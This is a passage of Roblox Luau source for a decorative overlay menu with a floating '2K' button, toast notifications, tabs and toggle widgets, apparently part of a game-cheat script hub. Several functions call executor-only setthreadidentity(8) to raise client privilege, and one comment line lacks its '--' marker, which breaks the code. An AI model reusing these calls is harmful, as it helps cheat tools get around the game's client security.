                                        activeCounterFrame.Name = "ActiveCounter"
                                        activeCounterFrame.Size = UDim2.new(0.32, 0, 1, 0)
                                        activeCounterFrame.AnchorPoint = Vector2.new(1, 0)
                                        activeCounterFrame.Position = UDim2.new(1, -14, 0, 0)
                                        activeCounterFrame.BackgroundTransparency = 1
                                        activeCounterFrame.Parent = statusSlab.Content

                                        local activeCounterLayout = Instance.new("UIListLayout")
                                        activeCounterLayout.FillDirection = Enum.FillDirection.Horizontal
                                        activeCounterLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
                                        activeCounterLayout.VerticalAlignment = Enum.VerticalAlignment.Center
                                        activeCounterLayout.SortOrder = Enum.SortOrder.LayoutOrder
                                        activeCounterLayout.Padding = UDim.new(0, 8)
                                        activeCounterLayout.Parent = activeCounterFrame

                                        local pulseDot = Instance.new("Frame")
                                        pulseDot.Name = "PulseDot"
                                        pulseDot.Size = UDim2.fromOffset(7, 7)
                                        pulseDot.BackgroundColor3 = currentTheme.C1
                                        pulseDot.BackgroundTransparency = 0.2
                                        pulseDot.LayoutOrder = 1
                                        pulseDot.Parent = activeCounterFrame

                                        local dotCorner = Instance.new("UICorner")
                                        dotCorner.CornerRadius = UDim.new(1, 0)
                                        dotCorner.Parent = pulseDot

                                        RegisterAccent(function(theme)
                                        pulseDot.BackgroundColor3 = theme.C1
                                        end)

                                        local activeCountLabel = Instance.new("TextLabel")
                                        activeCountLabel.Name = "CountLabel"
                                        activeCountLabel.Size = UDim2.fromOffset(80, 20)
                                        activeCountLabel.BackgroundTransparency = 1
                                        activeCountLabel.Font = Enum.Font.GothamBold
                                        activeCountLabel.Text = "0 ACTIVE"
                                        activeCountLabel.TextSize = 10
                                        activeCountLabel.TextColor3 = Color3.fromRGB(236, 243, 255)
                                        activeCountLabel.TextXAlignment = Enum.TextXAlignment.Right
                                        activeCountLabel.LayoutOrder = 2
                                        activeCountLabel.Parent = activeCounterFrame

                                        local rimState = "Idle"

                                        local function applyRimState()
                                        local color = Color3.fromRGB(255, 255, 255)
                                        if rimState == "Running" then
                                        color = currentTheme.C1
                                    elseif rimState == "Error" then
                                        color = Color3.fromRGB(255, 80, 90)
                                        end
                                        for _, slab in ipairs(allSlabs) do
                                        slab.RimStroke.Color = color
                                        if rimState == "Idle" and not slab.Locked then
                                        slab.RimStroke.Transparency = 0
                                        end
                                        end
                                        end
                                        RegisterAccent(applyRimState)

                                        -- "Idle", "Running" or "Error". Toggles drive Idle/Running
                                        Error sticks until cleared.
                                        function UI:SetState(stateName)
                                        rimState = stateName
                                        applyRimState()
                                        end

                                        local totalActiveToggles = 0
                                        local function updateActiveCounter(delta)
                                        totalActiveToggles = math.max(0, totalActiveToggles + delta)
                                        activeCountLabel.Text = string.format("%d ACTIVE", totalActiveToggles)
                                        if rimState ~= "Error" then
                                        UI:SetState(totalActiveToggles > 0 and "Running" or "Idle")
                                        end
                                        end

                                        -- ------------------------------------------------------------------------------
                                        -- Floating 2K Button (always on screen, opens and closes the menu)
                                        -- ------------------------------------------------------------------------------
                                        local crackBurst -- assigned below, the button fires it on press

                                        local ORB_SIZE = 60

                                        local orb = Instance.new("Frame")
                                        orb.Name = "PrismOrb"
                                        orb.Size = UDim2.fromOffset(ORB_SIZE, ORB_SIZE)
                                        orb.AnchorPoint = Vector2.new(0.5, 0.5)
                                        orb.BackgroundColor3 = Color3.fromRGB(8, 11, 19)
                                        orb.BackgroundTransparency = 0.10
                                        orb.Active = true
                                        orb.ZIndex = 40
                                        orb.Parent = screenGui
                                        mainMaid:GiveTask(orb)

                                        local function placeOrb(wanted)
                                        local vp = camera.ViewportSize
                                        orbPos = Vector2.new(math.clamp(wanted.X, 34, vp.X - 34), math.clamp(wanted.Y, 34, vp.Y - 34))
                                        orb.Position = UDim2.fromOffset(orbPos.X, orbPos.Y)
                                        end
                                        placeOrb(orbPos)

                                        local orbCorner = Instance.new("UICorner")
                                        orbCorner.CornerRadius = UDim.new(1, 0)
                                        orbCorner.Parent = orb

                                        local orbScale = Instance.new("UIScale")
                                        orbScale.Parent = orb

                                        -- Shockwave rings
                                        local orbRings = {}
                                        for index = 1, 2 do
                                        local ring = Instance.new("Frame")
                                        ring.Name = "Ring" .. index
                                        ring.AnchorPoint = Vector2.new(0.5, 0.5)
                                        ring.Position = UDim2.new(0.5, 0, 0.5, 0)
                                        ring.Size = UDim2.fromOffset(ORB_SIZE, ORB_SIZE)
                                        ring.BackgroundTransparency = 1
                                        ring.Parent = orb

                                        local ringCorner = Instance.new("UICorner")
                                        ringCorner.CornerRadius = UDim.new(1, 0)
                                        ringCorner.Parent = ring

                                        local ringStroke = Instance.new("UIStroke")
                                        ringStroke.Thickness = 1.5
                                        ringStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        ringStroke.Parent = ring

                                        orbRings[index] = { Frame = ring, Stroke = ringStroke, Phase = (index - 1) / 2 }
                                        end
                                        RegisterAccent(function(theme)
                                        orbRings[1].Stroke.Color = theme.C1
                                        orbRings[2].Stroke.Color = theme.C3
                                        end)

                                        local orbNoise = Instance.new("ImageLabel")
                                        orbNoise.Name = "OrbNoise"
                                        orbNoise.Size = UDim2.new(1, 0, 1, 0)
                                        orbNoise.BackgroundTransparency = 1
                                        orbNoise.Image = "rbxassetid://9968344227"
                                        orbNoise.ScaleType = Enum.ScaleType.Tile
                                        orbNoise.TileSize = UDim2.fromOffset(64, 64)
                                        orbNoise.ImageTransparency = 0.90
                                        orbNoise.Parent = orb

                                        local orbNoiseCorner = Instance.new("UICorner")
                                        orbNoiseCorner.CornerRadius = UDim.new(1, 0)
                                        orbNoiseCorner.Parent = orbNoise

                                        -- Diagonal shine that crosses the glass
                                        local orbShine = Instance.new("Frame")
                                        orbShine.Name = "Shine"
                                        orbShine.Size = UDim2.new(1, 0, 1, 0)
                                        orbShine.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        orbShine.BorderSizePixel = 0
                                        orbShine.Parent = orb

                                        local orbShineCorner = Instance.new("UICorner")
                                        orbShineCorner.CornerRadius = UDim.new(1, 0)
                                        orbShineCorner.Parent = orbShine

                                        local orbShineGrad = Instance.new("UIGradient")
                                        orbShineGrad.Rotation = 35
                                        orbShineGrad.Transparency = NumberSequence.new({
                                        NumberSequenceKeypoint.new(0, 1),
                                        NumberSequenceKeypoint.new(0.42, 1),
                                        NumberSequenceKeypoint.new(0.50, 0.55),
                                        NumberSequenceKeypoint.new(0.58, 1),
                                        NumberSequenceKeypoint.new(1, 1),
                                        })
                                        orbShineGrad.Parent = orbShine

                                        local orbStroke = Instance.new("UIStroke")
                                        orbStroke.Thickness = 2
                                        orbStroke.Color = Color3.fromRGB(255, 255, 255)
                                        orbStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        orbStroke.Parent = orb

                                        local orbStrokeGrad = Instance.new("UIGradient")
                                        orbStrokeGrad.Color = currentColorSequence
                                        orbStrokeGrad.Parent = orbStroke
                                        RegisterAccent(function(_, seq)
                                        orbStrokeGrad.Color = seq
                                        end)

                                        -- "2K": two colour-split copies behind a metallic face
                                        local function makeOrbText(name, transparency)
                                        local label = Instance.new("TextLabel")
                                        label.Name = name
                                        label.Size = UDim2.new(1, 0, 1, 0)
                                        label.BackgroundTransparency = 1
                                        label.Font = Enum.Font.GothamBold
                                        label.Text = "2K"
                                        label.TextSize = 20
                                        label.TextColor3 = Color3.fromRGB(255, 255, 255)
                                        label.TextTransparency = transparency
                                        label.Parent = orb
                                        return label
                                        end

                                        local orbSplitA = makeOrbText("SplitA", 0.30)
                                        local orbSplitB = makeOrbText("SplitB", 0.30)
                                        local orbFace = makeOrbText("Face", 0)

                                        local orbFaceGrad = Instance.new("UIGradient")
                                        orbFaceGrad.Parent = orbFace

                                        RegisterAccent(function(theme)
                                        orbSplitA.TextColor3 = theme.C1
                                        orbSplitB.TextColor3 = theme.C3
                                        orbFaceGrad.Color = ColorSequence.new({
                                        ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
                                        ColorSequenceKeypoint.new(0.5, theme.C1),
                                        ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255)),
                                        })
                                        end)

                                        -- Spark circling the rim
                                        local orbOrbit = Instance.new("Frame")
                                        orbOrbit.Name = "Orbit"
                                        orbOrbit.Size = UDim2.new(1, 0, 1, 0)
                                        orbOrbit.BackgroundTransparency = 1
                                        orbOrbit.Parent = orb

                                        local orbSpark = Instance.new("Frame")
                                        orbSpark.Name = "Spark"
                                        orbSpark.AnchorPoint = Vector2.new(0.5, 0.5)
                                        orbSpark.Position = UDim2.new(0.5, 0, 0, 0)
                                        orbSpark.Size = UDim2.fromOffset(7, 7)
                                        orbSpark.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        orbSpark.BorderSizePixel = 0
                                        orbSpark.Parent = orbOrbit

                                        local orbSparkCorner = Instance.new("UICorner")
                                        orbSparkCorner.CornerRadius = UDim.new(1, 0)
                                        orbSparkCorner.Parent = orbSpark

                                        local orbSparkStroke = Instance.new("UIStroke")
                                        orbSparkStroke.Thickness = 2
                                        orbSparkStroke.Transparency = 0.45
                                        orbSparkStroke.Parent = orbSpark
                                        RegisterAccent(function(theme)
                                        orbSparkStroke.Color = theme.C1
                                        end)

                                        local function updateOrb(dt)
                                        local clock = os.clock()
                                        orbStrokeGrad.Rotation = (orbStrokeGrad.Rotation + dt * 120) % 360
                                        orbFaceGrad.Rotation = (orbFaceGrad.Rotation + dt * 90) % 360
                                        orbOrbit.Rotation = (orbOrbit.Rotation + dt * 150) % 360
                                        orbShineGrad.Offset = Vector2.new(((clock * 0.35) % 1) * 4 - 2, 0)

                                        for _, ring in ipairs(orbRings) do
                                        local phase = (clock / 1.9 + ring.Phase) % 1
                                        local size = ORB_SIZE + 34 * phase
                                        ring.Frame.Size = UDim2.fromOffset(size, size)
                                        ring.Stroke.Transparency = 0.25 + 0.75 * phase
                                        end

                                        local glitching = (clock % 3.2) < 0.14
                                        local split = glitching and (2 + math.random() * 2) or 1
                                        local lift = glitching and 1 or 0
                                        orbSplitA.Position = UDim2.fromOffset(-split, lift)
                                        orbSplitB.Position = UDim2.fromOffset(split, -lift)
                                        end

                                        local function tweenOrbScale(value)
                                        TweenService:Create(orbScale, TweenInfo.new(0.22, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
                                        Scale = value,
                                        }):Play()
                                        end

                                        local isDraggingOrb = false
                                        local isHoveringOrb = false
                                        local orbDragStart = Vector2.new(0, 0)
                                        local orbOrigin = Vector2.new(0, 0)
                                        local orbTravelDist = 0

                                        orb.MouseEnter:Connect(function()
                                        isHoveringOrb = true
                                        if not isDraggingOrb then
                                        tweenOrbScale(1.12) end
                                        end)

                                        orb.MouseLeave:Connect(function()
                                        isHoveringOrb = false
                                        if not isDraggingOrb then
                                        tweenOrbScale(1) end
                                        end)

                                        orb.InputBegan:Connect(function(input)
                                        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
                                        isDraggingOrb = true
                                        orbTravelDist = 0
                                        orbDragStart = Vector2.new(input.Position.X, input.Position.Y)
                                        orbOrigin = orbPos
                                        tweenOrbScale(0.9)
                                        end
                                        end)

                                        mainMaid:GiveTask(UserInputService.InputChanged:Connect(function(input)
                                        if isDraggingOrb and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
                                        local diff = Vector2.new(input.Position.X, input.Position.Y) - orbDragStart
                                        orbTravelDist = math.max(orbTravelDist, diff.Magnitude)
                                        if orbTravelDist > 6 then
                                        placeOrb(orbOrigin + diff)
                                        end
                                        end
                                        end))

                                        mainMaid:GiveTask(UserInputService.InputEnded:Connect(function(input)
                                        if isDraggingOrb and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
                                        isDraggingOrb = false
                                        tweenOrbScale(isHoveringOrb and 1.12 or 1)
                                        if orbTravelDist <= 6 then
                                        crackBurst(orb.AbsolutePosition + orb.AbsoluteSize / 2)
                                        UI:Toggle()
                                    else
                                        saveSettings()
                                        end
                                        end
                                        end))

                                        -- ------------------------------------------------------------------------------
                                        -- Glass Crack Burst
                                        -- ------------------------------------------------------------------------------
                                        crackBurst = function(origin)
                                        for _ = 1, 4 do
                                        local pos = origin
                                        local angle = math.random() * math.pi * 2
                                        for step = 1, 6 do
                                        angle = angle + (math.random() - 0.5) * 1.1
                                        local length = math.random(18, 46)
                                        local nextPos = pos + Vector2.new(math.cos(angle), math.sin(angle)) * length
                                        local mid = (pos + nextPos) / 2

                                        local seg = Instance.new("Frame")
                                        seg.Name = "Crack"
                                        seg.AnchorPoint = Vector2.new(0.5, 0.5)
                                        seg.Size = UDim2.fromOffset(length, 2)
                                        seg.Position = UDim2.fromOffset(mid.X, mid.Y + guiInset.Y)
                                        seg.Rotation = math.deg(angle)
                                        seg.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        seg.BackgroundTransparency = 1
                                        seg.BorderSizePixel = 0
                                        seg.ZIndex = 50
                                        seg.Parent = splinterLayer

                                        local grad = Instance.new("UIGradient")
                                        grad.Color = currentColorSequence
                                        grad.Parent = seg

                                        task.delay(step * 0.018, function()
                                        seg.BackgroundTransparency = 0.05
                                        local fade = TweenService:Create(seg, TweenInfo.new(0.4, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        BackgroundTransparency = 1,
                                        })
                                        fade.Completed:Connect(function()
                                        seg:Destroy()
                                        end)
                                        fade:Play()
                                        end)

                                        pos = nextPos
                                        end
                                        end
                                    end

                                    -- ------------------------------------------------------------------------------
                                    -- Toast Notification System
                                    -- ------------------------------------------------------------------------------
                                    local activeToasts = {}

                                    local function reflowToastStack()
                                        for index, toastRecord in ipairs(activeToasts) do
                                        local targetY = 440 - (#activeToasts - index + 1) * 72
                                        TweenService:Create(toastRecord.Slab.Root, TweenInfo.new(0.40, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
                                        Position = UDim2.fromOffset(0, targetY)
                                        }):Play()
                                        end
                                    end

                                    local function removeToast(toastRecord)
                                        local foundIndex = table.find(activeToasts, toastRecord)
                                        if not foundIndex then
                                        return end
                                        table.remove(activeToasts, foundIndex)

                                        local exitTween = TweenService:Create(toastRecord.Slab.Root, TweenInfo.new(0.35, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
                                        Position = UDim2.fromOffset(320, toastRecord.Slab.Root.Position.Y.Offset)
                                        })
                                        exitTween:Play()
                                        exitTween.Completed:Connect(function()
                                        local slab = toastRecord.Slab
                                        slab.Unaccent()
                                        toastRecord.Unaccent()
                                        local at = table.find(allSurfaces, slab.Surface)
                                        if at then
                                        table.remove(allSurfaces, at) end
                                        slab.Root:Destroy()
                                        end)

                                        reflowToastStack()
                                        end

                                        function UI:Notify(options)
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8) elseif setidentity then
                                        setidentity(8) elseif set_thread_identity then
                                        set_thread_identity(8) end end)
                                        options = options or {}
                                        local toastTitle = string.upper(options.Title or "SYSTEM")
                                        local toastDesc = options.Text or ""
                                        local duration = options.Duration or 3

                                        if #activeToasts >= 4 then
                                        removeToast(activeToasts[1])
                                        end

                                        local toastSlab = makeGlass(toastContainer, {
                                        Size = UDim2.fromOffset(280, 64),
                                        Position = UDim2.fromOffset(320, 368),
                                        Radius = 8,
                                        Depth = 0,
                                        Lag = 0,
                                        Track = false,
                                        })

                                        toastSlab.Content.Visible = true
                                        toastSlab.Specular.Offset = Vector2.new(-1, 0)

                                        local toastTitleLabel = Instance.new("TextLabel")
                                        toastTitleLabel.Size = UDim2.new(1, -24, 0, 18)
                                        toastTitleLabel.Position = UDim2.fromOffset(12, 10)
                                        toastTitleLabel.BackgroundTransparency = 1
                                        toastTitleLabel.Font = Enum.Font.GothamBold
                                        toastTitleLabel.Text = toastTitle
                                        toastTitleLabel.TextSize = 12
                                        toastTitleLabel.TextColor3 = Color3.fromRGB(236, 243, 255)
                                        toastTitleLabel.TextXAlignment = Enum.TextXAlignment.Left
                                        toastTitleLabel.Parent = toastSlab.Content

                                        local toastBodyLabel = Instance.new("TextLabel")
                                        toastBodyLabel.Size = UDim2.new(1, -24, 0, 24)
                                        toastBodyLabel.Position = UDim2.fromOffset(12, 28)
                                        toastBodyLabel.BackgroundTransparency = 1
                                        toastBodyLabel.Font = Enum.Font.GothamBold
                                        toastBodyLabel.Text = toastDesc
                                        toastBodyLabel.TextSize = 12
                                        toastBodyLabel.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        toastBodyLabel.TextXAlignment = Enum.TextXAlignment.Left
                                        toastBodyLabel.TextWrapped = true
                                        toastBodyLabel.Parent = toastSlab.Content

                                        local progressBar = Instance.new("Frame")
                                        progressBar.Size = UDim2.new(1, 0, 0, 2)
                                        progressBar.Position = UDim2.new(0, 0, 1, -2)
                                        progressBar.BackgroundColor3 = currentTheme.C1
                                        progressBar.BorderSizePixel = 0
                                        progressBar.Parent = toastSlab.Content

                                        local unregisterBar = RegisterAccent(function(theme)
                                        progressBar.BackgroundColor3 = theme.C1
                                        end)

                                        TweenService:Create(progressBar, TweenInfo.new(duration, Enum.EasingStyle.Linear), {
                                        Size = UDim2.new(0, 0, 0, 2)
                                        }):Play()

                                        TweenService:Create(toastSlab.Specular, TweenInfo.new(0.50, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Offset = Vector2.new(1, 0)
                                        }):Play()

                                        local record = { Slab = toastSlab, Unaccent = unregisterBar }
                                        table.insert(activeToasts, record)
                                        reflowToastStack()

                                        task.delay(duration, function()
                                        removeToast(record)
                                        end)
                                        end

                                        -- ------------------------------------------------------------------------------
                                        -- Tab Switching & Row Entry Transition
                                        -- ------------------------------------------------------------------------------
                                        local isKeybindListeningGlobal = false

                                        local function switchTab(tabRecord)
                                        if activeTab == tabRecord then
                                        return end
                                        local previousTab = activeTab
                                        activeTab = tabRecord

                                        local targetY = tabRecord.Button.Position.Y.Offset
                                        TweenService:Create(dockLens, TweenInfo.new(0.42, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
                                        Position = UDim2.fromOffset(8, targetY)
                                        }):Play()

                                        TweenService:Create(dockLens, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Size = UDim2.new(1, -16, 0, 40)
                                        }):Play()

                                        task.delay(0.18, function()
                                        TweenService:Create(dockLens, TweenInfo.new(0.24, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
                                        Size = UDim2.new(1, -16, 0, 30)
                                        }):Play()
                                        end)

                                        for _, registered in ipairs(registeredTabs) do
                                        local isCurrent = (registered == tabRecord)
                                        TweenService:Create(registered.Button, TweenInfo.new(0.2), {
                                        TextColor3 = isCurrent and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(214, 224, 240)
                                        }):Play()
                                        end

                                        if previousTab then
                                        previousTab.Page.Visible = false
                                        end

                                        tabRecord.Page.Visible = true

                                        local rowCount = math.min(#tabRecord.Rows, 8)
                                        for idx = 1, rowCount do
                                        local row = tabRecord.Rows[idx]
                                        row.Wrapper.Position = UDim2.new(0, 0, 0, 8)
                                        row.Wrapper.BackgroundTransparency = 1
                                        row.Stroke.Transparency = 1
                                        if row.Title then
                                        row.Title.TextTransparency = 1 end
                                        if row.Desc then
                                        row.Desc.TextTransparency = 1 end

                                        task.delay((idx - 1) * 0.02, function()
                                        TweenService:Create(row.Wrapper, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Position = UDim2.new(0, 0, 0, 0),
                                        BackgroundTransparency = 0.95,
                                        }):Play()
                                        TweenService:Create(row.Stroke, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Transparency = 0.93,
                                        }):Play()
                                        if row.Title then
                                        TweenService:Create(row.Title, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        TextTransparency = 0,
                                        }):Play()
                                        end
                                        if row.Desc then
                                        TweenService:Create(row.Desc, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        TextTransparency = 0,
                                        }):Play()
                                        end
                                        end)
                                        end

                                        for idx = 9, #tabRecord.Rows do
                                        local row = tabRecord.Rows[idx]
                                        row.Wrapper.Position = UDim2.new(0, 0, 0, 0)
                                        row.Wrapper.BackgroundTransparency = 0.95
                                        row.Stroke.Transparency = 0.93
                                        if row.Title then
                                        row.Title.TextTransparency = 0 end
                                        if row.Desc then
                                        row.Desc.TextTransparency = 0 end
                                        end
                                        end

                                        -- ------------------------------------------------------------------------------
                                        -- Widget Builder Implementation
                                        -- ------------------------------------------------------------------------------
                                        local function createRowBase(parent, hasDesc, customHeight)
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8) elseif setidentity then
                                        setidentity(8) elseif set_thread_identity then
                                        set_thread_identity(8) end end)
                                        local baseHeight = customHeight or (hasDesc and 52 or 40)

                                        local rowContainer = Instance.new("Frame")
                                        rowContainer.Name = "RowContainer"
                                        rowContainer.Size = UDim2.new(1, 0, 0, baseHeight)
                                        rowContainer.BackgroundTransparency = 1
                                        rowContainer.ClipsDescendants = false
                                        rowContainer.Parent = parent

                                        local inner = Instance.new("Frame")
                                        inner.Name = "Inner"
                                        inner.Size = UDim2.new(1, 0, 1, 0)
                                        inner.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        inner.BackgroundTransparency = 0.95
                                        inner.Parent = rowContainer

                                        local corner = Instance.new("UICorner")
                                        corner.CornerRadius = UDim.new(0, 6)
                                        corner.Parent = inner

                                        local stroke = Instance.new("UIStroke")
                                        stroke.Thickness = 1
                                        stroke.Color = Color3.fromRGB(255, 255, 255)
                                        stroke.Transparency = 0.93
                                        stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        stroke.Parent = inner

                                        inner.MouseEnter:Connect(function()
                                        TweenService:Create(inner, TweenInfo.new(0.15), { BackgroundTransparency = 0.90 }):Play()
                                        end)

                                        inner.MouseLeave:Connect(function()
                                        TweenService:Create(inner, TweenInfo.new(0.15), { BackgroundTransparency = 0.95 }):Play()
                                        end)

                                        return rowContainer, inner, stroke
                                        end

                                        local function attachLabels(inner, nameText, descText)
                                        local title = Instance.new("TextLabel")
                                        title.Name = "Title"
                                        title.BackgroundTransparency = 1
                                        title.Font = Enum.Font.GothamBold
                                        title.Text = nameText or ""
                                        title.TextSize = 14
                                        title.TextColor3 = Color3.fromRGB(236, 243, 255)
                                        title.TextXAlignment = Enum.TextXAlignment.Left
                                        title.Parent = inner

                                        local desc = nil
                                        if descText and descText ~= "" then
                                        title.Size = UDim2.new(0.65, 0, 0, 18)
                                        title.Position = UDim2.fromOffset(12, 8)

                                        desc = Instance.new("TextLabel")
                                        desc.Name = "Desc"
                                        desc.Size = UDim2.new(0.65, 0, 0, 16)
                                        desc.Position = UDim2.fromOffset(12, 28)
                                        desc.BackgroundTransparency = 1
                                        desc.Font = Enum.Font.GothamBold
                                        desc.Text = descText
                                        desc.TextSize = 12
                                        desc.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        desc.TextXAlignment = Enum.TextXAlignment.Left
                                        desc.Parent = inner
                                    else
                                        title.Size = UDim2.new(0.65, 0, 1, 0)
                                        title.Position = UDim2.fromOffset(12, 0)
                                        end

                                        return title, desc
                                        end

                                        -- ------------------------------------------------------------------------------
                                        -- Tab / Section Construction
                                        -- ------------------------------------------------------------------------------
                                        function UI:Tab(tabTitle)
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8) elseif setidentity then
                                        setidentity(8) elseif set_thread_identity then
                                        set_thread_identity(8) end end)
                                        tabTitle = string.upper(tabTitle or "TAB")
                                        local tabIndex = #registeredTabs + 1

                                        local tabButton = Instance.new("TextButton")
                                        tabButton.Name = "TabBtn_" .. tabTitle
                                        tabButton.Size = UDim2.new(1, -16, 0, 30)
                                        tabButton.Position = UDim2.fromOffset(8, 14 + (tabIndex - 1) * 36)
                                        tabButton.BackgroundTransparency = 1
                                        tabButton.Font = Enum.Font.GothamBold
                                        tabButton.Text = tabTitle
                                        tabButton.TextSize = 12
                                        tabButton.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
                                        tabButton.TextStrokeTransparency = 0.55
                                        tabButton.TextColor3 = Color3.fromRGB(214, 224, 240)
                                        tabButton.AutoButtonColor = false
                                        tabButton.Parent = dockSlab.Content

                                        local pageFrame = Instance.new("ScrollingFrame")
                                        pageFrame.Name = "Page_" .. tabTitle
                                        pageFrame.Size = UDim2.new(1, 0, 1, 0)
                                        pageFrame.BackgroundTransparency = 1
                                        pageFrame.BorderSizePixel = 0
                                        pageFrame.ScrollBarThickness = 2
                                        pageFrame.ScrollBarImageColor3 = Color3.fromRGB(186, 198, 220)
                                        pageFrame.ScrollBarImageTransparency = 0.50
                                        pageFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
                                        pageFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
                                        pageFrame.Visible = false
                                        pageFrame.Parent = mainSlab.Content

                                        local pageLayout = Instance.new("UIListLayout")
                                        pageLayout.FillDirection = Enum.FillDirection.Vertical
                                        pageLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
                                        pageLayout.SortOrder = Enum.SortOrder.LayoutOrder
                                        pageLayout.Padding = UDim.new(0, 8)
                                        pageLayout.Parent = pageFrame

                                        local pagePadding = Instance.new("UIPadding")
                                        pagePadding.PaddingTop = UDim.new(0, 12)
                                        pagePadding.PaddingBottom = UDim.new(0, 12)
                                        pagePadding.PaddingLeft = UDim.new(0, 12)
                                        pagePadding.PaddingRight = UDim.new(0, 12)
                                        pagePadding.Parent = pageFrame

                                        local tabRecord = {
                                        Button = tabButton,
                                        Page = pageFrame,
                                        Rows = {},
                                        }

                                        table.insert(registeredTabs, tabRecord)

                                        tabButton.MouseButton1Click:Connect(function()
                                        switchTab(tabRecord)
                                        end)

                                        if #registeredTabs == 1 then
                                        switchTab(tabRecord)
                                        end

                                        local TabApi = {}

                                        function TabApi:Section(sectionTitle)
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8) elseif setidentity then
                                        setidentity(8) elseif set_thread_identity then
                                        set_thread_identity(8) end end)
                                        sectionTitle = string.upper(sectionTitle or "SECTION")

                                        local secFrame = Instance.new("Frame")
                                        secFrame.Name = "Section_" .. sectionTitle
                                        secFrame.Size = UDim2.new(1, 0, 0, 22)
                                        secFrame.BackgroundTransparency = 1
                                        secFrame.Parent = pageFrame

                                        local secLabel = Instance.new("TextLabel")
                                        secLabel.Name = "SecLabel"
                                        secLabel.Size = UDim2.fromOffset(200, 22)
                                        secLabel.BackgroundTransparency = 1
                                        secLabel.Font = Enum.Font.GothamBold
                                        secLabel.Text = sectionTitle
                                        secLabel.TextSize = 10
                                        secLabel.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        secLabel.TextXAlignment = Enum.TextXAlignment.Left
                                        secLabel.Parent = secFrame

                                        local hairline = Instance.new("Frame")
                                        hairline.Name = "Hairline"
                                        hairline.AnchorPoint = Vector2.new(0, 0.5)
                                        hairline.Position = UDim2.new(0, 204, 0.5, 0)
                                        hairline.Size = UDim2.new(1, -208, 0, 1)
                                        hairline.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        hairline.BorderSizePixel = 0
                                        hairline.Parent = secFrame

                                        local hairGrad = Instance.new("UIGradient")
                                        hairGrad.Color = currentColorSequence
                                        hairGrad.Transparency = NumberSequence.new({
                                        NumberSequenceKeypoint.new(0, 0),
                                        NumberSequenceKeypoint.new(1, 0.85),
                                        })
                                        hairGrad.Parent = hairline
                                        RegisterAccent(function(_, seq)
                                        hairGrad.Color = seq
                                        end)

                                        local SecApi = {}

                                        local function registerRow(wrapper, stroke, titleObj, descObj)
                                        table.insert(tabRecord.Rows, {
                                        Wrapper = wrapper,
                                        Stroke = stroke,
                                        Title = titleObj,
                                        Desc = descObj,
                                        })
                                        end

                                        -- Widget: Toggle
                                        function SecApi:Toggle(opts)
                                        opts = opts or {}
                                        local state = (opts.Default == true)
                                        local hasDesc = (opts.Desc and opts.Desc ~= "")
                                        local row, inner, stroke = createRowBase(pageFrame, hasDesc)
                                        local titleObj, descObj = attachLabels(inner, opts.Name, opts.Desc)
                                        registerRow(inner, stroke, titleObj, descObj)

                                        local capsule = Instance.new("Frame")
                                        capsule.Name = "Capsule"
                                        capsule.Size = UDim2.fromOffset(44, 22)
                                        capsule.AnchorPoint = Vector2.new(1, 0.5)
                                        capsule.Position = UDim2.new(1, -12, 0.5, 0)
                                        capsule.BackgroundColor3 = Color3.fromRGB(20, 24, 35)
                                        capsule.BackgroundTransparency = 0.30
                                        capsule.Parent = inner

                                        local capCorner = Instance.new("UICorner")
                                        capCorner.CornerRadius = UDim.new(0, 11)
                                        capCorner.Parent = capsule

                                        local capStroke = Instance.new("UIStroke")
                                        capStroke.Thickness = 1
                                        capStroke.Color = Color3.fromRGB(255, 255, 255)
                                        capStroke.Transparency = 0.88
                                        capStroke.Parent = capsule

                                        local capFill = Instance.new("Frame")
                                        capFill.Name = "Fill"
                                        capFill.Size = UDim2.new(1, 0, 1, 0)
                                        capFill.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        capFill.BackgroundTransparency = state and 0 or 1
                                        capFill.BorderSizePixel = 0
                                        capFill.Parent = capsule

                                        local capFillCorner = Instance.new("UICorner")
                                        capFillCorner.CornerRadius = UDim.new(0, 11)
                                        capFillCorner.Parent = capFill

                                        local capFillGrad = Instance.new("UIGradient")
                                        capFillGrad.Color = currentColorSequence
                                        capFillGrad.Parent = capFill
                                        RegisterAccent(function(_, seq)
